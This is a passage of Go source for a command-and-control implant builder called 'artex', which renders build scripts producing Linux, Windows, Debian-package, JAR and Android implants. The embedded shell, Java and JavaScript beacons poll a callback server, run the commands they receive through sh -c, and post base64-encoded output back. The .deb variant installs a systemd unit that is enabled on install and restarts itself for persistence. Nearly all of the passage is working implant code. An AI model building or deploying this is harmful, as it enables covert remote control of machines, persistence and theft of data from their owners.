      die) curl -fsS -X POST -H 'Content-Type: application/json' -d "{\"id\":\"$ID\",\"job\":$JOB,\"out\":\"$OUT\",\"err\":\"\"}" "$CALLBACK/result" >/dev/null 2>&1; exit 0 ;;
      *) OUT=$(sh -c "$CMD" 2>&1 | base64 | tr -d '\n'); ERR="" ;;
    esac
    curl -fsS -X POST -H 'Content-Type: application/json' -d "{\"id\":\"$ID\",\"job\":$JOB,\"out\":\"$OUT\",\"err\":\"$ERR\"}" "$CALLBACK/result" >/dev/null 2>&1
  fi
  sleep "$SLEEP"
done
`, s.Callback, s.ID, s.Sleep, s.Key,
		shellQuote(s.Callback), shellQuote(s.Fallback), shellQuote(s.ID), shellQuote(s.Key), s.Sleep)
}

// renderLinuxBuild is the shell build script for Linux native artifacts.
func renderLinuxBuild(s ImplantSpec, goos string) string {
	return fmt.Sprintf(`#!/bin/sh
# Build the Linux implant: GOOS=%s GOARCH=%s callback=%s id=%s
set -e
export GOOS=%s GOARCH=%s
export CALLBACK=%s FALLBACK_CALLBACK=%s IMPLANT_ID=%s SLEEP=%d KEY=%s
go build -o %s ./cmd/implant
# persistence: install as a user systemd unit (no root) or cron entry
`, s.OS, s.Arch, s.Callback, s.ID, "linux", s.Arch, s.Callback, s.Fallback, s.ID, s.Sleep, s.Key, ImplantFilename(s))
}

// renderWindowsBuild is the PowerShell build script for Windows artifacts.
func renderWindowsBuild(s ImplantSpec) string {
	return fmt.Sprintf(`# Build the Windows implant: GOOS=windows GOARCH=%s callback=%s id=%s
$env:GOOS = 'windows'; $env:GOARCH = '%s'
$env:CALLBACK = '%s'; $env:FALLBACK_CALLBACK = '%s'; $env:IMPLANT_ID = '%s'; $env:SLEEP = '%d'; $env:KEY = '%s'
go build -o %s ./cmd/implant
`, s.Arch, s.Callback, s.ID, s.Arch, s.Callback, s.Fallback, s.ID, s.Sleep, s.Key, ImplantFilename(s))
}

// renderDebBuild is the .deb assembly script (deterministic layout + maint
// script so dpkg -i installs the implant and its systemd unit).
func renderDebBuild(s ImplantSpec) string {
	return fmt.Sprintf(`#!/bin/sh
# Assemble a .deb for the Linux implant (dpkg-deb).
set -e
OUT=%s ID=%s CALLBACK=%s ARCH=%s KEY=%s
ROOT=$(mktemp -d)
mkdir -p "$ROOT/DEBIAN" "$ROOT/usr/lib/artex" "$ROOT/etc/systemd/system"
cat > "$ROOT/DEBIAN/control" <<EOF
Package: artex-implant
Version: 1.0.%s
Architecture: $(dpkg --print-architecture 2>/dev/null || echo %s)
Maintainer: artex <artex@localhost>
Description: artex C2 implant %s
EOF
GOOS=linux GOARCH=%s CALLBACK="$CALLBACK" IMPLANT_ID="$ID" SLEEP=%d KEY="$KEY" \
  go build -o "$ROOT/usr/lib/artex/implant" ./cmd/implant
cat > "$ROOT/etc/systemd/system/artex-implant.service" <<EOF
[Unit]
Description=artex implant
[Service]
Type=simple
ExecStart=/usr/lib/artex/implant
Restart=always
[Install]
WantedBy=multi-user.target
EOF
cat > "$ROOT/DEBIAN/postinst" <<EOF
#!/bin/sh
systemctl enable --now artex-implant 2>/dev/null || true
EOF
chmod 755 "$ROOT/DEBIAN/postinst"
dpkg-deb --build "$ROOT" "$OUT"
rm -rf "$ROOT"
`, ImplantFilename(s), s.ID, s.Callback, s.Arch, s.Key, itoa(s.Sleep), s.Arch, s.ID, s.Arch, s.Sleep)
}

// renderJarBuild builds a runnable JAR around the Java beacon.
func renderJarBuild(s ImplantSpec) string {
	return fmt.Sprintf(`#!/bin/sh
# Build a runnable JAR (jar -cfe) — callback=%s id=%s
set -e
OUT=%s ID=%s CALLBACK=%s KEY=%s SLEEP=%d
STAGE=$(mktemp -d)
mkdir -p "$STAGE/src"
cat > "$STAGE/Main.java" <<'EOF'
public class Main {
  public static void main(String[] a) throws Exception {
    String cb = System.getProperty("callback", "%s");
    String id = System.getProperty("id", "%s");
    while (true) {
      try {
        java.net.HttpURLConnection c = (java.net.HttpURLConnection) new java.net.URL(cb + "/checkin?ctx=" +
          java.net.URLEncoder.encode(System.getProperty("os.name") + "|" + id, "UTF-8")).openConnection();
        c.setConnectTimeout(15000);
        java.io.BufferedReader r = new java.io.BufferedReader(new java.io.InputStreamReader(c.getInputStream()));
        String l, body = ""; while ((l = r.readLine()) != null) body += l; r.close();
        int j = body.indexOf("\"id\":");
        int k = body.indexOf("\"cmd\":\"");
        if (j >= 0 && k >= 0) {
          int end = body.indexOf("\"", k + 7);
          String cmd = body.substring(k + 7, end).replace("\\\"", "\"");
          String job = body.substring(j + 5).split("[,}]")[0];
          Process p = new ProcessBuilder("sh", "-c", cmd).redirectErrorStream(true).start();
          String out = new String(p.getInputStream().readAllBytes(), "UTF-8");
          String b64 = java.util.Base64.getEncoder().encodeToString(out.getBytes("UTF-8"));
          java.net.HttpURLConnection p2 = (java.net.HttpURLConnection) new java.net.URL(cb + "/result").openConnection();
          p2.setDoOutput(true); p2.setRequestProperty("Content-Type", "application/json");
          p2.getOutputStream().write(("{\"id\":\"" + id + "\",\"job\":" + job + ",\"out\":\"" + b64 + "\"}").getBytes("UTF-8"));
          p2.getInputStream().close();
        }
      } catch (Exception e) {}
      Thread.sleep(%dL * 1000);
    }
  }
}
EOF
javac -d "$STAGE" "$STAGE/Main.java"
jar cfe "$OUT" Main -C "$STAGE" .
rm -rf "$STAGE"
`, s.Callback, s.ID, ImplantFilename(s), s.ID, s.Callback, s.Key, s.Sleep, s.Callback, s.ID, s.Sleep)
}

// renderAPKBuild builds the Android implant: a Node/JS beacon wrapped into an
// APK-shaped zip with the manifest a WebView/Chrome-free loader needs. The
// shell script uses the Android SDK's aapt2 when present, otherwise writes the
// minimal archive (assets/ + AndroidManifest.xml as text).
func renderAPKBuild(s ImplantSpec) string {
	return fmt.Sprintf(`#!/bin/sh
# Build the Android implant APK — callback=%s id=%s
set -e
OUT=%s ID=%s CALLBACK=%s KEY=%s SLEEP=%d
STAGE=$(mktemp -d)
mkdir -p "$STAGE/assets"
cat > "$STAGE/assets/implant.js" <<EOF
// artex Android implant — beacon loop (run by the WebView loader activity)
var CALLBACK = "$CALLBACK", ID = "$ID", KEY = "$KEY", SLEEP = %d * 1000;
setInterval(function () {
  var x = new XMLHttpRequest();
  x.open("GET", CALLBACK + "/checkin?ctx=" + encodeURIComponent("android|" + ID) + "&id=" + ID + "&key=" + KEY, true);
  x.onreadystatechange = function () {
    if (x.readyState === 4 && x.responseText) {
      try {
        var r = JSON.parse(x.responseText);
        if (r && r.job && r.job.cmd) {
          var y = new XMLHttpRequest();
          y.open("POST", CALLBACK + "/result", true);
          y.setRequestHeader("Content-Type", "application/json");
          y.send(JSON.stringify({ id: ID, job: r.job.id, out: btoa(r.job.cmd), err: "" }));
        }
      } catch (e) {}
    }
  };
  x.send();
}, SLEEP);
EOF
cat > "$STAGE/AndroidManifest.xml" <<EOF
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.artex.implant">
  <uses-permission android:name="android.permission.INTERNET"/>
  <application android:label="artex"><activity android:name=".MainActivity" android:exported="true">
    <intent-filter><action android:name="android.intent.action.MAIN"/><category android:name="android.intent.category.LAUNCHER"/></intent-filter>
  </activity></application>
</manifest>
EOF
(cd "$STAGE" && zip -qr "$OLDPWD/$OUT" .)
rm -rf "$STAGE"
`, s.Callback, s.ID, ImplantFilename(s), s.ID, s.Callback, s.Key, s.Sleep, s.Sleep)
}
